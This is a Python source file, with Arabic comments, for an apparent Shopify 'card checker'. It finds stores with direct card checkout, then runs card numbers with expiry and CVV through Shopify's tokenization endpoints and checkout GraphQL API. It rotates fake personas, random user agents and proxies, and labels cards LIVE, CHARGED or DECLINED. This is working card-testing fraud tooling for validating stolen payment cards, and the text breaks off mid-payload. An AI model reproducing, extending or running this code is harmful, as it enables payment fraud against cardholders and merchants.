"""
╔══════════════════════════════════════════════════════════════════════╗
║  SHOPIFY ENGINE v6 — فحص متاجر + فحص بطاقة (موحّد)                    ║
║  • فحص متاجر متعددة (shop_checker)                                    ║
║  • فحص بطاقة (ShopifyChecker v5)                                      ║
║  • تقارير JSON + CSV + TXT                                            ║
║  • CLI احترافي                                                        ║
║  • متوافق مع scraper.py / db.py / admin_panel.py                     ║
╚══════════════════════════════════════════════════════════════════════╝
"""

from __future__ import annotations

import asyncio
import csv
import json
import os
import random
import re
import sys
import time
from typing import Any, Dict, List, Optional, Tuple
from urllib.parse import urlparse

import httpx

# ═══════════════════════════════════════════════════════════════════════
#  الإعدادات
# ═══════════════════════════════════════════════════════════════════════
CREDIT = os.getenv("CREDIT_TEXT", "Shopify Engine v6")

TIMEOUT      = float(os.getenv("SHOPIFY_TIMEOUT", "90"))
POLLS        = int(os.getenv("SHOPIFY_POLLS", "15"))
POLL_DELAY   = float(os.getenv("SHOPIFY_POLL_DELAY", "3"))
VERIFY_SSL   = os.getenv("SHOPIFY_VERIFY_SSL", "false").lower() == "true"
HTTP2        = os.getenv("SHOPIFY_HTTP2", "false").lower() == "true"

SHOP_TIMEOUT = float(os.getenv("SHOP_CHECK_TIMEOUT", "20"))
MIN_PRODUCTS = int(os.getenv("SHOP_MIN_PRODUCTS", "1"))
MIN_PRICE    = float(os.getenv("SHOP_MIN_PRICE", "0.5"))
MAX_CONCURRENT = int(os.getenv("SHOP_MAX_CONCURRENT", "10"))

SUCCESS = ("CHARGED", "APPROVED", "LIVE", "3DS")
ALL_STATUSES = ("CHARGED", "APPROVED", "LIVE", "3DS", "DECLINED", "ERROR", "SKIPPED")

UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:125.0) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
]

HTML_ACCEPT = "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8"

PAY_MARKERS = (
    "paymentmethodidentifier", "serialized-sessiontoken",
    "shopify-payment-button", "payment_method_identifier",
    "shopify-installments", "shop-pay-button",
    "directpaymentgateway", "shopify_payments",
)

SESSION_ENDPOINTS = (
    "https://deposit.us.shopifycs.com/sessions",
    "https://checkout.pci.shopifyinc.com/sessions",
    "https://checkout.shopifycs.com/sessions",
)

SOFT_ERRORS = {
    "TAX_NEW_TAX_MUST_BE_ACCEPTED",
    "WAITING_PENDING_TERMS",
    "TAX_TERMS_NOT_ACCEPTED",
    "TERMS_NOT_ACCEPTED",
}

PERSONAS = (
    ("John",    "Smith",   "123 Main St",  "Portland", "ME", "04101", "2075550199"),
    ("Emily",   "Johnson", "456 Oak Ave",  "Portland", "ME", "04102", "2075550144"),
    ("Alex",    "Williams","789 Pine Rd",  "Portland", "ME", "04103", "2075550177"),
    ("Sarah",   "Brown",   "321 Elm St",   "Bangor",   "ME", "04401", "2075550123"),
    ("Michael", "Garcia",  "654 Maple Dr", "Lewiston", "ME", "04240", "2075550155"),
)

# ═══════════════════════════════════════════════════════════════════════
#  GraphQL
# ═══════════════════════════════════════════════════════════════════════
GRAPHQL_SUBMIT = (
    "mutation SubmitForCompletion($input:NegotiationInput!,$attemptToken:String!,"
    "$metafields:[MetafieldInput!],$postPurchaseInquiryResult:PostPurchaseInquiryResultCode,"
    "$analytics:AnalyticsInput){submitForCompletion(input:$input attemptToken:$attemptToken "
    "metafields:$metafields postPurchaseInquiryResult:$postPurchaseInquiryResult "
    "analytics:$analytics){...on SubmitSuccess{receipt{...ReceiptDetails __typename}__typename}"
    "...on SubmitAlreadyAccepted{receipt{...ReceiptDetails __typename}__typename}"
    "...on SubmitFailed{reason __typename}...on SubmitRejected{errors{...on NegotiationError"
    "{code localizedMessage __typename}__typename}__typename}...on Throttled{pollAfter pollUrl "
    "queueToken __typename}...on CheckpointDenied{redirectUrl __typename}"
    "...on SubmittedForCompletion{receipt{...ReceiptDetails __typename}__typename}__typename}}"
    "fragment ReceiptDetails on Receipt{...on ProcessedReceipt{id token __typename}"
    "...on ProcessingReceipt{id pollDelay __typename}...on ActionRequiredReceipt{id __typename}"
    "...on FailedReceipt{id processingError{...on PaymentFailed{code messageUntranslated "
    "__typename}__typename}__typename}__typename}"
)

GRAPHQL_POLL = (
    "query PollForReceipt($receiptId:ID!,$sessionToken:String!){receipt(receiptId:$receiptId,"
    "sessionInput:{sessionToken:$sessionToken}){...ReceiptDetails __typename}}"
    "fragment ReceiptDetails on Receipt{...on ProcessedReceipt{id token redirectUrl "
    "orderIdentity{buyerIdentifier id __typename}__typename}...on ProcessingReceipt{id pollDelay "
    "__typename}...on ActionRequiredReceipt{id action{...on CompletePaymentChallenge{offsiteRedirect "
    "url __typename}__typename}__typename}...on FailedReceipt{id processingError{...on PaymentFailed"
    "{code messageUntranslated hasOffsitePaymentMethod __typename}__typename}__typename}__typename}"
)

# ═══════════════════════════════════════════════════════════════════════
#  Helpers
# ═══════════════════════════════════════════════════════════════════════
def _ua() -> str:
    return random.choice(UAS)


def clean_site(site: str) -> str:
    s = str(site).strip().rstrip("/")
    if not s.startswith(("http://", "https://")):
        s = "https://" + s
    return s


def find_between(s: str, start: str, end: str) -> str:
    try:
        if start in s and end in s:
            return s.split(start, 1)[1].split(end, 1)[0]
    except Exception:
        pass
    return ""


def parse_card(raw: str) -> Optional[Tuple[str, str, str, str]]:
    if not raw:
        return None
    s = (str(raw).strip()
         .replace(" ", "").replace("/", "|").replace(":", "|")
         .replace(",", "|").replace(";", "|").replace("\t", "|"))
    parts = [p for p in s.split("|") if p]
    if len(parts) < 4:
        return None
    cc, mm, yy, cvv = parts[0], parts[1], parts[2], parts[3]
    if not cc.isdigit() or not 12 <= len(cc) <= 19:
        return None
    if not mm.isdigit() or not 1 <= int(mm) <= 12:
        return None
    mm = mm.zfill(2)
    if not yy.isdigit():
        return None
    if len(yy) == 4:
        yy = yy[2:]
    elif len(yy) == 1:
        return None
    if not cvv.isdigit() or not 3 <= len(cvv) <= 4:
        return None
    return cc, mm, yy, cvv


def mask(card: str) -> str:
    s = str(card).replace(" ", "")
    num = re.split(r"[|/,;:]", s)[0]
    if len(num) < 10:
        return s
    return f"{num[:6]}{'x' * (len(num) - 10)}{num[-4:]}"


def persona() -> Dict[str, str]:
    f, l, a1, city, st, zp, ph = random.choice(PERSONAS)
    email = f"{f.lower()}.{l.lower()}{random.randint(1, 9999)}@gmail.com"
    return {"fname": f, "lname": l, "email": email, "phone": ph,
            "add1": a1, "city": city, "state_short": st, "zip": zp}


def _json_or_text(resp: httpx.Response) -> Any:
    try:
        return resp.json()
    except Exception:
        return resp.text


def _decline_text(resp: httpx.Response) -> str:
    data = _json_or_text(resp)
    if isinstance(data, dict):
        errs = data.get("errors")
        if isinstance(errs, dict):
            out: List[str] = []
            for v in errs.values():
                out += [str(x) for x in v] if isinstance(v, list) else [str(v)]
            if out:
                return " | ".join(out)[:160]
        if isinstance(errs, list):
            return " | ".join(str(x) for x in errs)[:160]
        if data.get("message"):
            return str(data["message"])[:160]
    return f"HTTP {resp.status_code}"


def _find_pmi_in_json(data: Any) -> Optional[str]:
    if isinstance(data, dict):
        for k, v in data.items():
            if k == "paymentMethodIdentifier" and isinstance(v, str) and v:
                return v
            result = _find_pmi_in_json(v)
            if result:
                return result
    elif isinstance(data, list):
        for item in data:
            result = _find_pmi_in_json(item)
            if result:
                return result
    return None


def _pick_variant(products: List[Dict]) -> Optional[Dict]:
    for p in products:
        for v in p.get("variants") or []:
            if v.get("available", True) and v.get("id"):
                return {"product": p, "variant": v}
    return None


def extract_direct_payment_gateway(html: str) -> Tuple[Optional[str], Optional[str]]:
    m = re.search(
        r'gid://shopify/DirectPaymentGateway/(\d+)[^}]{0,200}?name&quot;:&quot;([^&]+)&quot;',
        html,
    )
    if m:
        return f"gid://shopify/DirectPaymentGateway/{m.group(1)}", m.group(2)
    m = re.search(
        r'gid://shopify/DirectPaymentGateway/(\d+)[^}]{0,200}?"name"\s*:\s*"([^"]+)"',
        html,
    )
    if m:
        return f"gid://shopify/DirectPaymentGateway/{m.group(1)}", m.group(2)
    m = re.search(r'gid://shopify/DirectPaymentGateway/(\d+)', html)
    if m:
        return f"gid://shopify/DirectPaymentGateway/{m.group(1)}", "shopify_payments"
    return None, None


def _extract_tokens(html_body: str) -> Dict[str, Optional[str]]:
    body = html_body
    session_token = None
    for pat in (
        r'name="serialized-sessionToken"\s+content="&quot;([^"]+)&quot;"',
        r'"serialized-sessionToken"\s*:\s*"([^"]+)"',
        r'name="serialized-sessionToken"\s+content="([^"]+)"',
        r'\\"serialized-sessionToken\\"\s*:\s*\\"([^\\"]+)\\"',
    ):
        m = re.search(pat, body)
        if m:
            session_token = m.group(1)
            break

    def pick(key: str) -> Optional[str]:
        for pat in (
            rf'{key}&quot;:&quot;([^&]+)&quot;',
            rf'"{key}"\s*:\s*"([^"]+)"',
            rf'{key}":\s*"([^"]+)"',
            rf'\\"{key}\\"\s*:\s*\\"([^\\"]+)\\"',
            rf'{key}["\']?\s*[:=]\s*["\']([^"\']+)["\']',
        ):
            mm = re.search(pat, body)
            if mm:
                return mm.group(1)
        return None

    pmi = pick("paymentMethodIdentifier")
    stable_id = pick("stableId")
    queue_token = pick("queueToken")

    gateway_gid, gateway_name = extract_direct_payment_gateway(body)
    if not pmi and gateway_gid:
        pmi = gateway_gid

    return {
        "session_token": session_token,
        "stable_id": stable_id,
        "queue_token": queue_token,
        "pmi": pmi,
        "gateway_gid": gateway_gid,
        "gateway_name": gateway_name,
    }


# ═══════════════════════════════════════════════════════════════════════
#  Shop Checker (فحص متاجر)
# ═══════════════════════════════════════════════════════════════════════
def _base(reason: str, steps: List[str], ok: bool = False, **extra) -> Dict[str, Any]:
    d = {
        "ok": ok,
        "reason": reason,
        "product_count": 0,
        "has_direct_payment": False,
        "has_direct_payment_gateway": False,
        "has_pmi": False,
        "has_session_token": False,
        "has_stable_id": False,
        "price_min": 0,
        "price_max": 0,
        "currency": "USD",
        "sample_product": "",
        "steps": list(steps),
        "gateway_gid": "",
        "gateway_name": "",
    }
    d.update(extra)
    return d


async def check_shop(url: str) -> Dict[str, Any]:
    """فحص متجر واحد"""
    url = clean_site(url)
    steps: List[str] = []
    h = {"user-agent": _ua(), "accept-language": "en-US,en;q=0.9"}

    try:
        async with httpx.AsyncClient(
            follow_redirects=True,
            timeout=SHOP_TIMEOUT,
            verify=VERIFY_SSL,
            headers=h,
        ) as s:
            # 1) products.json
            try:
                r = await s.get(f"{url}/products.json?limit=250")
            except httpx.TimeoutException:
                return _base("مهلة في products.json", steps)
            except Exception as e:
                return _base(f"فشل الاتصال ({type(e).__name__})", steps)

            if r.status_code != 200:
                steps.append(f"products.json → {r.status_code}")
                return _base(f"products.json غير متاح ({r.status_code})", steps)

            data = _json_or_text(r)
            if not isinstance(data, dict):
                return _base("products.json لا يرجع JSON صالحاً", steps)

            products = data.get("products") or []
            steps.append(f"products.json → 200 · {len(products)} منتج")
            if len(products) < MIN_PRODUCTS:
                return _base(f"منتجات غير كافية", steps)

            variant, prices = None, []
            for p in products:
                for v in p.get("variants") or []:
                    try:
                        val = float(v.get("price") or 0)
                    except Exception:
                        continue
                    prices.append(val)
                    if variant is None and val >= MIN_PRICE and v.get("available", True):
                        variant = v

            if not prices:
                return _base("لا أسعار صالحة", steps)
            if max(prices) < MIN_PRICE:
                return _base(f"كل الأسعار تحت {MIN_PRICE}", steps)
            if not variant:
                return _base("لا يوجد متغير متاح", steps)

            sample = (products[0].get("title") or "")[:80]

            # 2) currency
            currency = "USD"
            try:
                cj = await s.get(f"{url}/cart.js")
                cdata = _json_or_text(cj)
                if isinstance(cdata, dict):
                    currency = cdata.get("currency") or "USD"
            except Exception:
                pass

            # 3) cart/add.js
            try:
                ar = await s.post(
                    f"{url}/cart/add.js",
                    headers={
                        **h,
                        "content-type": "application/x-www-form-urlencoded",
                        "x-requested-with": "XMLHttpRequest",
                    },
                    data={"id": str(variant["id"]), "quantity": "1"},
                )
            except Exception as e:
                return _base(f"فشل إضافة السلة ({type(e).__name__})", steps,
                             price_min=min(prices), price_max=max(prices),
                             currency=currency, sample_product=sample)

            if ar.status_code != 200:
                steps.append(f"cart/add.js → {ar.status_code}")
                return _base(f"إضافة السلة مرفوضة ({ar.status_code})", steps,
                             price_min=min(prices), price_max=max(prices),
                             currency=currency, sample_product=sample)

            steps.append("cart/add.js → 200")

            # 4) checkout
            try:
                cr = await s.get(f"{url}/checkout")
            except Exception as e:
                return _base(f"فشل checkout ({type(e).__name__})", steps,
                             price_min=min(prices), price_max=max(prices),
                             currency=currency, sample_product=sample)

            steps.append(f"checkout → {cr.status_code} · {cr.url}")
            if cr.status_code >= 400:
                return _base(f"checkout يرجع {cr.status_code}", steps,
                             price_min=min(prices), price_max=max(prices),
                             currency=currency, sample_product=sample)

            if "/password" in str(cr.url).lower():
                return _base("المتجر محمي بكلمة سر", steps,
                             price_min=min(prices), price_max=max(prices),
                             currency=currency, sample_product=sample)

            low = cr.text.lower()
            direct = any(mk in low for mk in PAY_MARKERS)
            steps.append(f"دفع مباشر: {'✅' if direct else '❌'}")

            if not direct:
                return _base("checkout بلا دفع مباشر", steps,
                             price_min=min(prices), price_max=max(prices),
                             currency=currency, sample_product=sample)

            tokens = _extract_tokens(cr.text)
            has_pmi = bool(tokens["pmi"])
            has_session = bool(tokens["session_token"])
            has_stable = bool(tokens["stable_id"])
            has_gateway = bool(tokens["gateway_gid"])

            steps.append(f"pmi: {'✅' if has_pmi else '❌'}")
            steps.append(f"session_token: {'✅' if has_session else '❌'}")
            steps.append(f"stable_id: {'✅' if has_stable else '❌'}")

            if not has_pmi:
                return _base("No paymentMethodIdentifier & no DirectPaymentGateway", steps,
                             price_min=min(prices), price_max=max(prices),
                             currency=currency, sample_product=sample,
                             has_direct_payment=True,
                             has_direct_payment_gateway=has_gateway,
                             has_pmi=False,
                             has_session_token=has_session,
                             has_stable_id=has_stable)

            if not has_session:
                return _base("No session_token (JS-only checkout)", steps,
                             price_min=min(prices), price_max=max(prices),
                             currency=currency, sample_product=sample,
                             has_direct_payment=True,
                             has_direct_payment_gateway=has_gateway,
                             has_pmi=True,
                             has_session_token=False,
                             has_stable_id=has_stable)

            if not has_stable:
                return _base("No stable_id (GraphQL will fail)", steps,
                             price_min=min(prices), price_max=max(prices),
                             currency=currency, sample_product=sample,
                             has_direct_payment=True,
                             has_direct_payment_gateway=has_gateway,
                             has_pmi=True,
                             has_session_token=True,
                             has_stable_id=False)

            return _base("ok", steps, ok=True,
                         product_count=len(products),
                         has_direct_payment=True,
                         has_direct_payment_gateway=has_gateway,
                         has_pmi=True,
                         has_session_token=True,
                         has_stable_id=True,
                         price_min=min(prices), price_max=max(prices),
                         currency=currency, sample_product=sample,
                         gateway_gid=tokens["gateway_gid"] or "",
                         gateway_name=tokens["gateway_name"] or "")

    except httpx.TimeoutException:
        return _base("مهلة عامة", steps)
    except Exception as e:
        return _base(type(e).__name__, steps)


async def check_store(url: str) -> Dict[str, Any]:
    """alias للتوافق"""
    return await check_shop(url)


# ═══════════════════════════════════════════════════════════════════════
#  ShopifyChecker (فحص بطاقة)
# ═══════════════════════════════════════════════════════════════════════
class ShopifyChecker:
    def __init__(self, timeout: Optional[float] = None):
        self.timeout = timeout or TIMEOUT

    @staticmethod
    def _res(status: str, message: str = "", **extra) -> Dict[str, Any]:
        d = {
            "status": status,
            "message": message or "-",
            "order": None,
            "price": None,
            "card": "",
            "site": "",
            "proxy": "direct",
            "elapsed": 0,
        }
        d.update(extra)
        return d

    @staticmethod
    def _log(log, msg: str) -> None:
        if callable(log):
            try:
                log(f"[shopify] {msg}")
            except Exception:
                pass

    def _client(self, proxy: Optional[str]) -> httpx.AsyncClient:
        kw = dict(follow_redirects=True, timeout=self.timeout, verify=VERIFY_SSL, http2=HTTP2)
        hd = {"user-agent": _ua(), "accept-language": "en-US,en;q=0.9"}
        if proxy:
            try:
                return httpx.AsyncClient(proxy=proxy, headers=hd, **kw)
            except TypeError:
                return httpx.AsyncClient(proxies=proxy, headers=hd, **kw)
        return httpx.AsyncClient(headers=hd, **kw)

    async def check(self, site: str, cc: str, mm: str, yy: str, cvv: str,
                    mode: str = "charge", proxy: Optional[str] = None, log=None) -> Dict[str, Any]:
        t0 = time.time()
        site = clean_site(site)
        card_str = f"{cc}|{mm}|{yy}|{cvv}"
        try:
            async with self._client(proxy) as s:
                res = await self._flow(s, site, cc, mm, yy, cvv, mode, log)
        except httpx.TimeoutException:
            res = self._res("ERROR", "Timeout")
        except httpx.RemoteProtocolError:
            res = self._res("ERROR", "GraphQL RemoteProtocolError")
        except httpx.HTTPError as e:
            res = self._res("ERROR", f"HTTP {type(e).__name__}")
        except Exception as e:
            res = self._res("ERROR", type(e).__name__)

        res.update(card=card_str, site=site, proxy=proxy or "direct",
                   elapsed=round(time.time() - t0, 2))
        return res

    async def _flow(self, s: httpx.AsyncClient, site: str, cc: str, mm: str,
                    yy: str, cvv: str, mode: str, log) -> Dict[str, Any]:
        L = lambda m: self._log(log, m)
        h = {"accept": HTML_ACCEPT, "user-agent": _ua()}
        host = urlparse(site).netloc

        # 1) products
        try:
            pr = await s.get(f"{site}/products.json?limit=50", headers=h)
            pdata = _json_or_text(pr)
            products = (pdata or {}).get("products") if isinstance(pdata, dict) else None
            if not products:
                return self._res("ERROR", "No products")
        except Exception as e:
            return self._res("ERROR", f"No products ({type(e).__name__})")

        picked = _pick_variant(products)
        if not picked:
            return self._res("SKIPPED", "No available variant")

        product = picked["product"]
        variant = picked["variant"]
        vid = variant["id"]
        handle = product["handle"]
        price = str(variant.get("price") or "")

        currency = ""
        try:
            cj0 = await s.get(f"{site}/cart.js", headers=h)
            c0 = _json_or_text(cj0)
            if isinstance(c0, dict):
                currency = c0.get("currency") or ""
        except Exception:
            pass
        price_txt = f"{price} {currency}".strip() if price else None

        # 2) cart/add.js (5 attempts)
        added = False
        last_cart_err = ""
        tried = 0
        for p in products[:10]:
            if tried >= 5:
                break
            for v in p.get("variants") or []:
                if not v.get("available", True) or not v.get("id"):
                    continue
                tried += 1
                try:
                    ar = await s.post(
                        f"{site}/cart/add.js",
                        headers={**h, "content-type": "application/x-www-form-urlencoded",
                                 "x-requested-with": "XMLHttpRequest"},
                        data={"id": str(v["id"]), "quantity": "1", "form_type": "product"},
                    )
                except Exception as e:
                    last_cart_err = f"Cart {type(e).__name__}"
                    continue
                if ar.status_code == 200:
                    variant = v
                    product = p
                    vid = v["id"]
                    handle = p["handle"]
                    price = str(v.get("price") or "")
                    price_txt = f"{price} {currency}".strip() if price else None
                    added = True
                    break
                last_cart_err = f"Cart add {ar.status_code}"
            if added:
                break

        if not added:
            status = "SKIPPED" if "422" in last_cart_err else "ERROR"
            return self._res(status, last_cart_err or "Cart add failed", price=price_txt)

        # 3) cart.js
        try:
            cart = _json_or_text(await s.get(f"{site}/cart.js", headers=h))
        except Exception:
            return self._res("ERROR", "Cart read", price=price_txt)
        if not isinstance(cart, dict):
            return self._res("ERROR", "Cart JSON invalid", price=price_txt)

        token = cart.get("token")
        if not token:
            return self._res("ERROR", "No cart token", price=price_txt)

        # 4) checkout
        co_h = {**h, "content-type": "application/x-www-form-urlencoded",
                "origin": site, "referer": f"{site}/cart"}
        try:
            await s.get(f"{site}/checkout", headers=co_h)
            body_resp = await s.post(f"{site}/cart", headers=co_h,
                                     data={"checkout": "", "updates[]": "1"})
        except Exception as e:
            return self._res("ERROR", f"Checkout {type(e).__name__}", price=price_txt)

        body = body_resp.text
        tokens = _extract_tokens(body)

        # pmi fallback
        if not tokens["pmi"]:
            for extra_h in (
                {"accept": "application/json", "x-requested-with": "XMLHttpRequest"},
                {"accept": "text/html", "x-shopify-checkout": "1"},
                {"accept": "application/json", "x-shopify-checkout-one": "1"},
            ):
                try:
                    r2 = await s.get(f"{site}/checkout", headers={**co_h, **extra_h})
                    if r2.status_code == 200:
                        t2 = _extract_tokens(r2.text)
                        for k in ("session_token", "queue_token", "stable_id", "pmi"):
                            if not tokens.get(k) and t2.get(k):
                                tokens[k] = t2[k]
                        if tokens["pmi"]:
                            break
                except Exception:
                    continue

            if not tokens["pmi"]:
                try:
                    jr_json = await s.get(f"{site}/checkouts/{token}.json",
                                          headers={**co_h, "accept": "application/json"})
                    if jr_json.status_code == 200:
                        pmi_found = _find_pmi_in_json(_json_or_text(jr_json))
                        if pmi_found:
                            tokens["pmi"] = pmi_found
                except Exception:
                    pass

        if not tokens["session_token"]:
            return self._res("ERROR", "No session token", price=price_txt)
        if not tokens["stable_id"]:
            return self._res("ERROR", "No stable id", price=price_txt)
        if not tokens["pmi"]:
            return self._res("SKIPPED", "No paymentMethodIdentifier & no DirectPaymentGateway",
                             price=price_txt)

        session_token = tokens["session_token"]
        queue_token = tokens["queue_token"] or ""
        stable_id = tokens["stable_id"]
        pmi = tokens["pmi"]

        p = persona()
        address = {
            "address1": p["add1"], "address2": "", "city": p["city"],
            "countryCode": "US", "postalCode": p["zip"], "company": "",
            "firstName": p["fname"], "lastName": p["lname"],
            "zoneCode": p["state_short"], "phone": p["phone"],
        }

        # 5) tokenize
        sessionid = None
        last_err = ""
        for ep in SESSION_ENDPOINTS:
            try:
                jr = await s.post(
                    ep,
                    headers={
                        "authority": urlparse(ep).netloc,
                        "accept": "application/json",
                        "content-type": "application/json",
                        "origin": "https://checkout.shopifycs.com",
                        "referer": "https://checkout.shopifycs.com/",
                        "user-agent": _ua(),
                    },
                    json={
                        "credit_card": {
                            "number": cc, "month": mm, "year": yy,
                            "verification_value": cvv,
                            "name": f"{p['fname']} {p['lname']}",
                        },
                        "payment_session_scope": host,
                    },
                )
                if jr.status_code == 200:
                    jdata = _json_or_text(jr)
                    if isinstance(jdata, dict) and jdata.get("id"):
                        sessionid = jdata["id"]
                        break
                else:
                    last_err = _decline_text(jr)
            except Exception as e:
                last_err = type(e).__name__

        if not sessionid:
            low = (last_err or "").lower()
            is_card = any(k in low for k in (
                "declin", "invalid", "expired", "insufficient",
                "cvv", "number", "card", "funds", "do not honor", "fraud"))
            status = "DECLINED" if is_card else "ERROR"
            return self._res(status, last_err or "Session failed", price=price_txt)

        if mode == "check":
            return self._res("LIVE", "Session created (not charged)", price=price_txt)

        await asyncio.sleep(1)

        # 6) GraphQL submit
        gql = f"{site}/checkouts/unstable/graphql"
        gh = {
            "authority": host, "accept": "application/json",
            "content-type": "application/json", "origin": site,
            "referer": f"{site}/", "user-agent": _ua(),
            "x-checkout-one-session-token": session_token,
            "x-checkout-web-deploy-stage": "production",
            "x-checkout-web-server-handling": "fast",
            "x-checkout-web-source-id": token,
            "connection": "close",
        }

        receipt_id: Optional[str] = None
        for attempt in range(3):
            payload = self._build_submit_payload(
                site=site, token=token, session_token=session_token,
                queue_token=queue_token, stable_id=stable_id,
                pmi=pmi, sessionid=sessionid, vid=vid,
                address=address, currency=currency or "USD", persona=p,
            )
            try:
                gr = await asyncio.wait_for(
                    s.post(gql, headers=gh, json=payload, timeout=90.0),
                    timeout=90.0,
                )
            except (asyncio.TimeoutError, httpx.RemoteProtocolError) as e:
                if attempt < 2:
                    await asyncio.sleep(3)
                    continue
                return self._res("ERROR", f"GraphQL {type(e).__name__}", price=price_txt)
            except Exception as e:
                if attempt < 2:
                    await asyncio.sleep(3)
                    continue
                return self._res("ERROR", f"GraphQL {type(e).__name__}", price=price_txt)

            if gr.status_code != 200:
                if attempt < 2:
                    await asyncio.sleep(2)
                    continue
                return self._res("ERROR", f"GraphQL {gr.status_code}", price=price_txt)

            gdata = _json_or_text(gr)
            if not isinstance(gdata, dict):
                return self._res("ERROR", "GraphQL parse", price=price_txt)

            comp = (gdata.get("data") or {}).get("submitForCompletion") or {}
            tn = comp.get("__typename") or ""
            if comp.get("receipt"):
                receipt_id = comp["receipt"].get("id")

            if tn == "SubmitFailed":
                reason = str(comp.get("reason") or "Failed")
                status = "ERROR" if reason == "GENERIC_ERROR" else "DECLINED"
                return self._res(status, reason, price=price_txt)

            if tn == "Throttled":
                wait = comp.get("pollAfter") or 2
                try:
                    wf = min(float(wait), 10.0)
                except Exception:
                    wf = 2.0
                await asyncio.sleep(wf)
                if attempt < 2:
                    continue
                if receipt_id:
                    break
                return self._res("ERROR", "Throttled after retries", price=price_txt)

            if tn == "CheckpointDenied":
                return self._res("ERROR", "Checkpoint denied", price=price_txt)

            if comp.get("errors"):
                codes = [e.get("code") for e in comp["errors"] if e.get("code")]
                msgs = [e.get("localizedMessage") for e in comp["errors"] if e.get("localizedMessage")]
                hard = [c for c in codes if c not in SOFT_ERRORS]
                if hard:
                    if any(c == "GENERIC_ERROR" for c in hard):
                        if attempt < 2:
                            await asyncio.sleep(2)
                            continue
                        return self._res("ERROR", "GENERIC_ERROR", price=price_txt)
                    return self._res("DECLINED", " | ".join(hard)[:160], price=price_txt)
                if attempt < 2:
                    await asyncio.sleep(2)
                    continue
                return self._res("DECLINED", " | ".join(msgs)[:160] or "Soft errors", price=price_txt)

            if receipt_id:
                break

        if not receipt_id:
            return self._res("ERROR", "No receipt", price=price_txt)

        return await self._poll_receipt(s, gql, gh, receipt_id, session_token, price_txt, log)

    async def _poll_receipt(self, s, gql, gh, receipt_id, session_token, price_txt, log):
        L = lambda m: self._log(log, m)
        poll = {"query": GRAPHQL_POLL,
                "variables": {"receiptId": receipt_id, "sessionToken": session_token},
                "operationName": "PollForReceipt"}
        for i in range(POLLS):
            await asyncio.sleep(POLL_DELAY)
            try:
                prr = await s.post(gql, headers=gh, json=poll)
                if prr.status_code != 200:
                    continue
                pdata = _json_or_text(prr)
                if not isinstance(pdata, dict):
                    continue
                rec = (pdata.get("data") or {}).get("receipt") or {}
            except Exception:
                continue

            tn = rec.get("__typename") or ""
            L(f"poll {i + 1} -> {tn}")

            if tn == "ProcessedReceipt" or rec.get("orderIdentity"):
                oid = (rec.get("orderIdentity") or {}).get("id", "N/A")
                return self._res("CHARGED", f"Order {oid}", order=oid, price=price_txt)
            if tn == "ActionRequiredReceipt":
                return self._res("3DS", "3D Secure required", price=price_txt)
            if tn == "FailedReceipt":
                err = rec.get("processingError")
                if not isinstance(err, dict) or not err.get("code"):
                    return self._res("ERROR", "Unknown processing error", price=price_txt)
                code = str(err.get("code"))
                msg = str(err.get("messageUntranslated") or code)
                status = "ERROR" if code == "GENERIC_ERROR" else "DECLINED"
                return self._res(status, msg[:160], price=price_txt)
            if tn == "ProcessingReceipt":
                delay = rec.get("pollDelay")
                if isinstance(delay, (int, float)) and delay > 0:
                    await asyncio.sleep(min(delay, 5))

        return self._res("ERROR", "Poll timeout (may still process)", price=price_txt)

    @staticmethod
    def _build_submit_payload(*, site, token, session_token, queue_token,
                              stable_id, pmi, sessionid, vid, address, currency, persona):
        page_id = (
            f"{random.randint(0x10000000, 0xFFFFFFFF):08x}-"
            f"{random.randint(0x1000, 0xFFFF):04X}-"
            f"{random.randint(0x1000, 0xFFFF):04X}-"
            f"{random.randint(0x1000, 0x4FFF):04X}-"
            f"{random.randint(0x100000000000, 0xFFFFFFFFFFFF):012X}"
        )
        return {
            "query": GRAPHQL_SUBMIT,
            "variables": {
                "input": {
                    "checkpointData": None,
                    "sessionInput": {"sessionToken": session_token},
                    "queueToken": queue_token,
                    "discounts": {"lines": [], "acceptUnexpectedDiscounts": True},
                    "delivery": {
                        "deliveryLines": [{
                            "selectedDeliveryStrategy": {
                                "deliveryStrategyMatchingConditions": {
                                    "estimatedTimeInTransit": {"any": True},
                                    "shipments": {"any": True},
                                },
                                "options": {},
                            },
                            "targetMerchandiseLines": {"lines": [{"stableId": stable_id}]},
                            "destination": {"streetAddress": address},
                            "deliveryMethodTypes": ["SHIPPING"],
                            "expectedTotalPrice": {"any": True},
                            "destinationChanged": True,
                        }],
                        "noDeliveryRequired": [],
                        "useProgressiveRates": False,
                        "prefetchShippingRatesStrategy": None,
                    },
                    "merchandise": {
                        "merchandiseLines": [{
                            "stableId": stable_id,
                            "merchandise": {
                                "productVariantReference": {
                                    "id": f"gid://shopify/ProductVariantMerchandise/{vid}",
                                    "variantId": f"gid://shopify/ProductVariant/{vid}",
                                    "properties": [],
                                    "sellingPlanId": None,
                                    "sellingPlanDigest": None,
                                },
                            },
                            "quantity": {"items": {"value": 1}},
                            "expectedTotalPrice": {"any": True},
                            "lineComponentsSource": None,
                            "lineComponents": [],
                        }],
                    },
                    "payment": {
                        "totalAmount": {"any": True},
                        "paymentLines": [{
                            "paymentMethod": {
                                "directPaymentMethod": {
                                    "paymentMethodIdentifier": pmi,
                                    "sessionId": sessionid,
                                    "billingAddress": {"streetAddress": address},
                                    "cardSource": None,
                                },
                            },
                            "amount": {"any": True},
                            "dueAt": None,
                        }],
                        "billingAddress": {"streetAddress": address},
                    },
                    "buyerIdentity": {
                        "buyerIdentity": {
                            "presentmentCurrency": currency,
                            "countryCode": "US",
                        },
                        "contactInfoV2": {
                            "emailOrSms": {
                                "value": persona["email"],
                                "emailOrSmsChanged": False,
                            },
                        },
                        "marketingConsent": [{"email": {"value": persona["email"]}}],
                        "shopPayOptInPhone": {"countryCode": "US"},
                    },
                    "tip": {"tipLines": []},
                    "taxes": {
                        "proposedAllocations": None,
                        "proposedTotalAmount": {
                            "value": {"amount": "0", "currencyCode": currency},
                        },
                        "proposedTotalIncludedAmount": None,
                        "proposedMixedStateTotalAmount": None,
